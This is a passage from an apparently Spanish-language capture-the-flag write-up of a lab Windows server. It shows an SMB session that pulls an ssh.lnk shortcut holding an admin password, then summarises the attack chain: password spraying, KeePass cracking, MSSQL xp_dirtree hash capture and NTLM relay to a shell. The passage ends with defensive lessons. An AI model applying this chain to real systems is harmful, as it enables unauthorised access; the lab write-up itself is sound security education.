drw-rw-rw-          0  Fri May 22 11:27:34 2026 NetHood
```

Accedemos a `Documents`:

```
# cd documents
# ls
```

**Resultado:**

```
drw-rw-rw-          0  Fri May 22 12:33:40 2026 .
drw-rw-rw-          0  Fri May 22 11:27:34 2026 ..
drw-rw-rw-          0  Fri May 22 11:27:34 2026 My Music
drw-rw-rw-          0  Fri May 22 11:27:34 2026 My Pictures
drw-rw-rw-          0  Fri May 22 11:27:34 2026 My Videos
-rw-rw-rw-       1500  Fri May 22 12:33:40 2026 ssh.lnk
```

Descargamos `ssh.lnk`:

```
# get ssh.lnk
```

**Hallazgo:** hemos descargado `ssh.lnk`, un acceso directo que probablemente contiene credenciales. Al inspeccionarlo con `cat` se revela:

```
cat /home/kali/ssh.lnk
```

**Resultado (extracto):**

```
L?F ??o??C???o??C???TC?p?P?O? ?:i?+00?/C:\V1?\ӁWindows@ ﾨR?@\Ӂ.?
...
C:\Windows\System32\OpenSSH\ssh.exe)..\..\..\Windows\System32\OpenSSH\ssh.exe:\Windows\System32\OpenSSH#admin@10.0.0.1 -p RRxcgEJSpZPnQAR90?%?
...
```

**Análisis:** el archivo `ssh.lnk` contiene un comando SSH con la contraseña `RRxcgEJSpZPnQAR90` para el usuario `admin`. Esta es la credencial de la **cuenta local de administrador**.

---

## Fase 8: Acceso como administrador y flag final

Con la contraseña obtenida, nos autenticamos como `admin` y leemos la flag de root.

Una vez dentro, se lee la flag de root.

---

## 📌 Conclusión

1. **Reconocimiento** → Windows Server 2022 **standalone (workgroup)** con SMB, WinRM y RDP; sin servicios de Active Directory; SMB signing no requerido.
2. **Enumeración SMB anónima** → share `HR` accesible, filtración de contraseña temporal `MegaCorp2026!` y nombres de nuevos empleados.
3. **Password spraying contra cuentas locales** → `tim.torner` y `jose.castillo` comprometidos; `tim.torner` con acceso a `IT`.
4. **Share IT** → base KeePass `Database.kdb`; crackeo con `john` → contraseña maestra `princess` → credenciales de `fred.green`.
5. **Acceso como `fred.green`** → WinRM y escritura en `IT`; flag de usuario.
6. **Enumeración** → MSSQL en 1433; túnel Chisel.
7. **MSSQL** → `xp_dirtree` fuerza autenticación de la cuenta local `sysadmin` → hash NetNTLMv2.
8. **NTLM relay** → `ntlmrelayx` retransmite a SMB local → shell interactiva SMB como `sysadmin`.
9. **Perfil de `sysadmin`** → `ssh.lnk` con credenciales de `admin` (`RRxcgEJSpZPnQAR90`).
10. **Acceso como `admin`** → flag de root.

---

## 📚 Lecciones aprendidas

1. **Los shares SMB anónimos pueden filtrar información crítica**  
   El share `HR` exponía una contraseña temporal y nombres de empleados, lo que permitió un password spraying exitoso contra las cuentas locales del servidor. Restringir el acceso anónimo a shares y no almacenar credenciales en archivos accesibles.

2. **Las contraseñas temporales compartidas son un riesgo**  
   La contraseña `MegaCorp2026!` funcionaba en varias cuentas locales. Cada empleado debe tener una contraseña temporal única y forzar el cambio en el primer inicio de sesión.

3. **Las bases de datos KeePass en shares son un objetivo prioritario**  
   `Database.kdb` estaba en el share `IT` y su contraseña maestra era débil (`princess`). Proteger los gestores de contraseñas con contraseñas maestras robustas y no almacenarlos en shares de red.

4. **MSSQL con autenticación Windows local y `xp_dirtree` permite capturar hashes NTLM**  
   `xp_dirtree` fuerza al servicio MSSQL a autenticarse contra un recurso UNC controlado por el atacante, enviando el hash NetNTLMv2 de la cuenta local bajo la que corre el servicio. Restringir el uso de procedimientos extendidos y ejecutar MSSQL con una cuenta de servicio de bajo privilegio.

5. **NTLM relay es efectivo cuando SMB signing no es requerido**  
   La ausencia de SMB signing permitió retransmitir la autenticación de `sysadmin` al propio servidor SMB, obteniendo una shell interactiva. Habilitar SMB signing en todos los servidores Windows, incluso en entornos workgroup.

6. **Los accesos directos y archivos de configuración pueden contener credenciales**  
   `ssh.lnk` contenía la contraseña de la cuenta local `admin` en texto claro. Auditar los perfiles de usuario en busca de credenciales almacenadas y evitar guardar contraseñas en archivos de acceso directo.

7. **Los entornos workgroup no están exentos de riesgos**  
   Aunque no haya Active Directory, las cuentas locales del servidor siguen siendo objetivos valiosos. La enumeración SMB, el password spraying contra el SAM local y el NTLM relay son técnicas igualmente aplicables.
